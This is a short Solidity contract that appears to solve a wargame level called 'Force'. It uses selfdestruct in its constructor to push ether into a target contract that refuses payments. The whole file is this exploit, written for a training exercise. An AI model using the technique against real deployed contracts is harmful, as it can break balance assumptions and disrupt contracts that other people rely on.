// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./Level07_Force.sol";

contract ForceAttacker {
    Force public target;

    constructor(address _address) payable {
        target = Force(_address);
        selfdestruct(payable(_address));
    }
}
